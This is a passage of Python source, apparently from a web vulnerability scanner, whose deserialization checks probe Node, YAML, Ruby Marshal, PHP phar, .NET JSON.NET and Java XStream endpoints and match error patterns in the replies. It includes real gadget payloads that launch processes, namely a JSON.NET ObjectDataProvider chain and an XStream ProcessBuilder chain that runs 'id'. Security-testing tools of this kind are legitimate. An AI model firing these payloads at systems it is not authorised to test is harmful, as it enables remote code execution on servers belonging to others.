                            (p for p in NODE_DESER_ERRORS if p.search(body)),
                            NODE_DESER_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="node_serialize",
                            injection_point="parameter",
                            payload_used=f"param '{pname}' = {payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.5 + 0.15 * len(matches), 0.90),
                        ))
                        logger.warning(f"[DESER][Node] Param '{pname}' error-detected @ {url}")
                        break

            # Test via POST with JSON body (Node.js apps often accept JSON)
            for payload_name, payload_str in payloads:
                resp = await self._safe_request(
                    session, "POST", url,
                    data=payload_str,
                    headers={"Content-Type": "application/json"},
                )
                if not resp:
                    continue

                body, status, elapsed = resp
                matches = self._match_patterns(body, NODE_DESER_ERRORS)
                if matches:
                    evidence_pat = next(
                        (p for p in NODE_DESER_ERRORS if p.search(body)),
                        NODE_DESER_ERRORS[0],
                    )
                    results.append(DeserResult(
                        url=url,
                        technique="node_serialize",
                        injection_point="body",
                        payload_used=f"POST JSON body = {payload_name}",
                        evidence=self._extract_evidence(body, evidence_pat),
                        confidence=min(0.5 + 0.15 * len(matches), 0.90),
                    ))
                    logger.warning(f"[DESER][Node] POST JSON body error-detected @ {url}")
                    break

            # Cookie injection
            cookie_names = ["session", "profile", "data", "user", "token"]
            for cname in cookie_names:
                for payload_name, payload_str in payloads[:2]:
                    resp = await self._safe_request(
                        session, "GET", url,
                        cookies={cname: payload_str},
                    )
                    if not resp:
                        continue

                    body, status, elapsed = resp
                    matches = self._match_patterns(body, NODE_DESER_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in NODE_DESER_ERRORS if p.search(body)),
                            NODE_DESER_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="node_serialize",
                            injection_point="cookie",
                            payload_used=f"cookie '{cname}' = {payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.5 + 0.15 * len(matches), 0.85),
                        ))
                        logger.warning(f"[DESER][Node] Cookie '{cname}' vulnerable @ {url}")
                        break

        except Exception as exc:
            logger.debug(f"[DESER][Node] Error scanning {url}: {exc}")

    # ──────────────────────────────────────────────────────────────
    # 6. YAML Deserialization
    # ──────────────────────────────────────────────────────────────

    async def _check_yaml_deser(
        self,
        url: str,
        session: aiohttp.ClientSession,
        params: Dict[str, List[str]],
        results: List[DeserResult],
    ) -> None:
        """Detect YAML deserialization on YAML-accepting endpoints."""
        try:
            payloads = _yaml_payloads()

            # Strategy 1: POST with YAML content type
            for content_type in YAML_CONTENT_TYPES:
                for payload_name, payload_str in payloads:
                    resp = await self._safe_request(
                        session, "POST", url,
                        data=payload_str,
                        headers={"Content-Type": content_type},
                    )
                    if not resp:
                        continue

                    body, status, elapsed = resp

                    # Check for YAML-specific errors
                    matches = self._match_patterns(body, YAML_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in YAML_ERRORS if p.search(body)),
                            YAML_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="yaml_load",
                            injection_point="body",
                            payload_used=f"POST ({content_type}) = {payload_name}: {payload_str[:60]}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.55 + 0.15 * len(matches), 0.90),
                        ))
                        logger.warning(
                            f"[DESER][YAML] POST body triggered {len(matches)} "
                            f"error(s) with {payload_name} @ {url}"
                        )
                        return  # one finding is enough for YAML POST

                    # Check for successful deserialization (e.g., response reflects deserialized value)
                    if payload_name == "yaml_python_apply" and "42" in body and status == 200:
                        results.append(DeserResult(
                            url=url,
                            technique="yaml_load",
                            injection_point="body",
                            payload_used=f"POST ({content_type}) = {payload_name}",
                            evidence="YAML !!python/object/apply:builtins.int deserialized successfully — value 42 reflected",
                            confidence=0.85,
                        ))
                        logger.warning(f"[DESER][YAML] Unsafe YAML load confirmed @ {url}")
                        return

            # Strategy 2: inject YAML into parameters (some apps parse YAML from params)
            for pname in params:
                for payload_name, payload_str in payloads[:3]:  # limit
                    test_url = self._build_url_with_param(url, pname, payload_str, params)
                    resp = await self._safe_request(session, "GET", test_url)
                    if not resp:
                        continue

                    body, status, elapsed = resp
                    matches = self._match_patterns(body, YAML_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in YAML_ERRORS if p.search(body)),
                            YAML_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="yaml_load",
                            injection_point="parameter",
                            payload_used=f"param '{pname}' = {payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.45 + 0.15 * len(matches), 0.85),
                        ))
                        logger.warning(f"[DESER][YAML] Param '{pname}' YAML-error @ {url}")
                        break

        except Exception as exc:
            logger.debug(f"[DESER][YAML] Error scanning {url}: {exc}")

    # ──────────────────────────────────────────────────────────────
    # 7. Ruby Marshal
    # ──────────────────────────────────────────────────────────────

    async def _check_ruby_marshal(
        self,
        url: str,
        session: aiohttp.ClientSession,
        params: Dict[str, List[str]],
        results: List[DeserResult],
    ) -> None:
        """Detect Ruby Marshal deserialization in cookies and parameters."""
        try:
            # Passive: check params for Ruby Marshal base64 prefix
            for pname, pvals in params.items():
                for val in pvals:
                    if val.startswith(RUBY_MARSHAL_B64_PREFIX):
                        results.append(DeserResult(
                            url=url,
                            technique="ruby_marshal",
                            injection_point="parameter",
                            payload_used=f"(passive) param '{pname}' contains Ruby Marshal prefix BAg",
                            evidence="Parameter value starts with Ruby Marshal magic bytes (\\x04\\x08 base64)",
                            confidence=0.75,
                        ))
                        logger.warning(f"[DESER][Ruby] Passive: param '{pname}' @ {url}")

            payloads = _ruby_marshal_payloads()

            # Cookie injection (Ruby on Rails session cookies often use Marshal)
            cookie_names = ["_session_id", "_session", "rack.session", "session", "user_session"]
            for cname in cookie_names:
                for payload_name, payload_b64 in payloads:
                    resp = await self._safe_request(
                        session, "GET", url,
                        cookies={cname: payload_b64},
                    )
                    if not resp:
                        continue

                    body, status, elapsed = resp
                    matches = self._match_patterns(body, RUBY_MARSHAL_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in RUBY_MARSHAL_ERRORS if p.search(body)),
                            RUBY_MARSHAL_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="ruby_marshal",
                            injection_point="cookie",
                            payload_used=f"cookie '{cname}' = {payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.55 + 0.15 * len(matches), 0.90),
                        ))
                        logger.warning(f"[DESER][Ruby] Cookie '{cname}' vulnerable @ {url}")
                        break

            # Param injection
            for pname in params:
                for payload_name, payload_b64 in payloads[:3]:
                    test_url = self._build_url_with_param(url, pname, payload_b64, params)
                    resp = await self._safe_request(session, "GET", test_url)
                    if not resp:
                        continue

                    body, status, elapsed = resp
                    matches = self._match_patterns(body, RUBY_MARSHAL_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in RUBY_MARSHAL_ERRORS if p.search(body)),
                            RUBY_MARSHAL_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="ruby_marshal",
                            injection_point="parameter",
                            payload_used=f"param '{pname}' = {payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.50 + 0.15 * len(matches), 0.85),
                        ))
                        logger.warning(f"[DESER][Ruby] Param '{pname}' error-detected @ {url}")
                        break

            # Check baseline response body for Ruby Marshal patterns
            resp = await self._safe_request(session, "GET", url)
            if resp:
                body, status, _ = resp
                if RUBY_MARSHAL_B64_PREFIX in body:
                    b64_in_body = re.search(
                        r'(?:value|data|session)=["\']?(BAg[A-Za-z0-9+/=]+)', body
                    )
                    if b64_in_body:
                        results.append(DeserResult(
                            url=url,
                            technique="ruby_marshal",
                            injection_point="body",
                            payload_used="(passive) response body contains Ruby Marshal base64",
                            evidence=f"Found Marshal data in response: {b64_in_body.group(0)[:200]}",
                            confidence=0.60,
                        ))

        except Exception as exc:
            logger.debug(f"[DESER][Ruby] Error scanning {url}: {exc}")

    # ──────────────────────────────────────────────────────────────────
    # PHP Phar Deserialization (phar:// wrapper)
    # ──────────────────────────────────────────────────────────────────

    PHAR_ERRORS: List[re.Pattern] = [
        re.compile(r'phar error', re.I),
        re.compile(r'RecursiveDirectoryIterator', re.I),
        re.compile(r'PharData', re.I),
        re.compile(r'Phar::mapPhar', re.I),
        re.compile(r'is not a valid phar', re.I),
        re.compile(r'phar:\/\/', re.I),
        re.compile(r'UnexpectedValueException.*phar', re.I),
        re.compile(r'__wakeup', re.I),
    ]

    async def _check_php_phar(
        self, url: str, session: aiohttp.ClientSession,
        params: Dict[str, List[str]], results: List[DeserResult],
    ):
        """Test PHP Phar deserialization via phar:// stream wrapper.

        If file-related functions (file_exists, is_dir, fopen, etc.) process
        user input, injecting phar:// triggers deserialization of the Phar's
        metadata, even on non-.phar files (polyglot JPEG/Phar).
        """
        try:
            phar_payloads = [
                ("phar_basic", "phar://test.phar/test"),
                ("phar_jpg", "phar://uploads/avatar.jpg/test"),
                ("phar_relative", "phar://../uploads/test.phar"),
                ("phar_encoded", "phar%3A%2F%2Ftest.phar%2Ftest"),
                ("phar_null", "phar://test.phar\x00.jpg"),
            ]

            # File-related parameter names more likely to trigger
            file_params = {'file', 'path', 'filename', 'img', 'image', 'src',
                           'source', 'include', 'dir', 'document', 'folder',
                           'template', 'page', 'load', 'read', 'fetch'}

            # Prioritize file-related params
            sorted_params = sorted(
                params.keys(),
                key=lambda p: 0 if p.lower() in file_params else 1,
            )

            for pname in sorted_params[:4]:
                for payload_name, payload in phar_payloads:
                    test_url = self._build_url_with_param(url, pname, payload, params)
                    resp = await self._safe_request(session, "GET", test_url)
                    if not resp:
                        continue

                    body, status, elapsed = resp
                    matches = self._match_patterns(body, self.PHAR_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in self.PHAR_ERRORS if p.search(body)),
                            self.PHAR_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="php_phar",
                            injection_point="parameter",
                            payload_used=f"param '{pname}' = {payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.60 + 0.15 * len(matches), 0.90),
                        ))
                        logger.warning(f"[DESER][Phar] Param '{pname}' triggered phar error @ {url}")
                        return  # One finding per URL is enough

            # Also try POST body
            for payload_name, payload in phar_payloads[:2]:
                for ct in ["application/x-www-form-urlencoded"]:
                    resp = await self._safe_request(
                        session, "POST", url,
                        headers={"Content-Type": ct},
                        data=f"file={quote(payload)}",
                    )
                    if not resp:
                        continue
                    body, status, elapsed = resp
                    matches = self._match_patterns(body, self.PHAR_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in self.PHAR_ERRORS if p.search(body)),
                            self.PHAR_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="php_phar",
                            injection_point="body",
                            payload_used=f"POST file={payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.55 + 0.15 * len(matches), 0.85),
                        ))
                        return

        except Exception as exc:
            logger.debug(f"[DESER][Phar] Error scanning {url}: {exc}")

    # ──────────────────────────────────────────────────────────────────
    # .NET JSON.NET TypeNameHandling + BinaryFormatter
    # ──────────────────────────────────────────────────────────────────

    DOTNET_JSON_ERRORS: List[re.Pattern] = [
        re.compile(r'Newtonsoft\.Json\.JsonSerializationException', re.I),
        re.compile(r'TypeNameHandling', re.I),
        re.compile(r'System\.Runtime\.Serialization', re.I),
        re.compile(r'BinaryFormatter', re.I),
        re.compile(r'ObjectStateFormatter', re.I),
        re.compile(r'SerializationException', re.I),
        re.compile(r'\$type.*System\.', re.I),
        re.compile(r'Type.*is not resolved', re.I),
        re.compile(r'JsonReaderException', re.I),
    ]

    async def _check_dotnet_json(
        self, url: str, session: aiohttp.ClientSession,
        params: Dict[str, List[str]], results: List[DeserResult],
    ):
        """Test .NET JSON.NET TypeNameHandling.Auto and BinaryFormatter deserialization.

        JSON.NET with TypeNameHandling.Auto allows $type key to instantiate
        arbitrary types. BinaryFormatter uses AAEAAAD base64 magic.
        """
        try:
            # JSON.NET $type injection payloads
            json_payloads = [
                ("jsonnet_objectdataprovider", '{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","ObjectInstance":{"$type":"System.Diagnostics.Process, System"},"MethodName":"Start"}'),
                ("jsonnet_typeconfuse", '{"$type":"System.Data.DataSet, System.Data","Tables":[{"TableName":"test"}]}'),
                ("jsonnet_identity", '{"$type":"System.Security.Principal.WindowsIdentity, mscorlib","System.Security.ClaimsIdentity.actor":"test"}'),
                ("jsonnet_probe", '{"$type":"System.String, mscorlib","$value":"deser_probe"}'),
            ]

            # BinaryFormatter magic (AAEAAAD) base64 payloads
            bf_magic = base64.b64encode(bytes.fromhex("00010000")).decode()  # minimal header
            bf_payloads = [
                ("binaryformatter_probe", "AAEAAAD/////"),  # truncated .NET binary
            ]

            # Test JSON body with $type
            for payload_name, payload in json_payloads:
                resp = await self._safe_request(
                    session, "POST", url,
                    headers={"Content-Type": "application/json"},
                    data=payload,
                )
                if not resp:
                    continue
                body, status, elapsed = resp
                matches = self._match_patterns(body, self.DOTNET_JSON_ERRORS)
                if matches:
                    evidence_pat = next(
                        (p for p in self.DOTNET_JSON_ERRORS if p.search(body)),
                        self.DOTNET_JSON_ERRORS[0],
                    )
                    results.append(DeserResult(
                        url=url,
                        technique="dotnet_json_typename",
                        injection_point="body",
                        payload_used=payload_name,
                        evidence=self._extract_evidence(body, evidence_pat),
                        confidence=min(0.65 + 0.15 * len(matches), 0.95),
                    ))
                    logger.warning(f"[DESER][.NET JSON] TypeNameHandling detected @ {url}")
                    return

            # Test BinaryFormatter in parameters
            for pname in list(params.keys())[:3]:
                for payload_name, payload in bf_payloads:
                    test_url = self._build_url_with_param(url, pname, payload, params)
                    resp = await self._safe_request(session, "GET", test_url)
                    if not resp:
                        continue
                    body, status, elapsed = resp
                    matches = self._match_patterns(body, self.DOTNET_JSON_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in self.DOTNET_JSON_ERRORS if p.search(body)),
                            self.DOTNET_JSON_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="dotnet_binaryformatter",
                            injection_point="parameter",
                            payload_used=f"param '{pname}' = {payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.55 + 0.15 * len(matches), 0.85),
                        ))
                        return

        except Exception as exc:
            logger.debug(f"[DESER][.NET JSON] Error scanning {url}: {exc}")

    # ──────────────────────────────────────────────────────────────────
    # Java XStream Deserialization
    # ──────────────────────────────────────────────────────────────────

    XSTREAM_ERRORS: List[re.Pattern] = [
        re.compile(r'com\.thoughtworks\.xstream', re.I),
        re.compile(r'XStreamException', re.I),
        re.compile(r'CannotResolveClassException', re.I),
        re.compile(r'ConversionException', re.I),
        re.compile(r'No such type', re.I),
        re.compile(r'ForbiddenClassException', re.I),
    ]

    async def _check_java_xstream(
        self, url: str, session: aiohttp.ClientSession,
        params: Dict[str, List[str]], results: List[DeserResult],
    ):
        """Test Java XStream XML deserialization.

        XStream deserializes XML into Java objects. Gadgets use
        <sorted-set>, <dynamic-proxy>, <java.util.PriorityQueue> etc.
        """
        try:
            xstream_payloads = [
                ("xstream_sorted_set", '<sorted-set><string>test</string><dynamic-proxy><interface>java.lang.Comparable</interface><handler class="java.beans.EventHandler"><target class="java.lang.ProcessBuilder"><command><string>id</string></command></target><action>start</action></handler></dynamic-proxy></sorted-set>'),
                ("xstream_contact", '<contact><name>test</name></contact>'),
                ("xstream_probe", '<object-stream><string>deser_probe</string></object-stream>'),
            ]

            xml_cts = [
                "application/xml",
                "text/xml",
                "application/x-www-form-urlencoded",
            ]

            for payload_name, payload in xstream_payloads:
                for ct in xml_cts[:2]:  # Try XML content types
                    resp = await self._safe_request(
                        session, "POST", url,
                        headers={"Content-Type": ct},
                        data=payload,
                    )
                    if not resp:
                        continue
                    body, status, elapsed = resp
                    matches = self._match_patterns(body, self.XSTREAM_ERRORS + JAVA_DESER_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in self.XSTREAM_ERRORS + JAVA_DESER_ERRORS if p.search(body)),
                            self.XSTREAM_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="java_xstream",
                            injection_point="body",
                            payload_used=f"{payload_name} (CT: {ct})",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.60 + 0.15 * len(matches), 0.90),
                        ))
                        logger.warning(f"[DESER][XStream] XML deser detected @ {url}")
                        return

        except Exception as exc:
            logger.debug(f"[DESER][XStream] Error scanning {url}: {exc}")
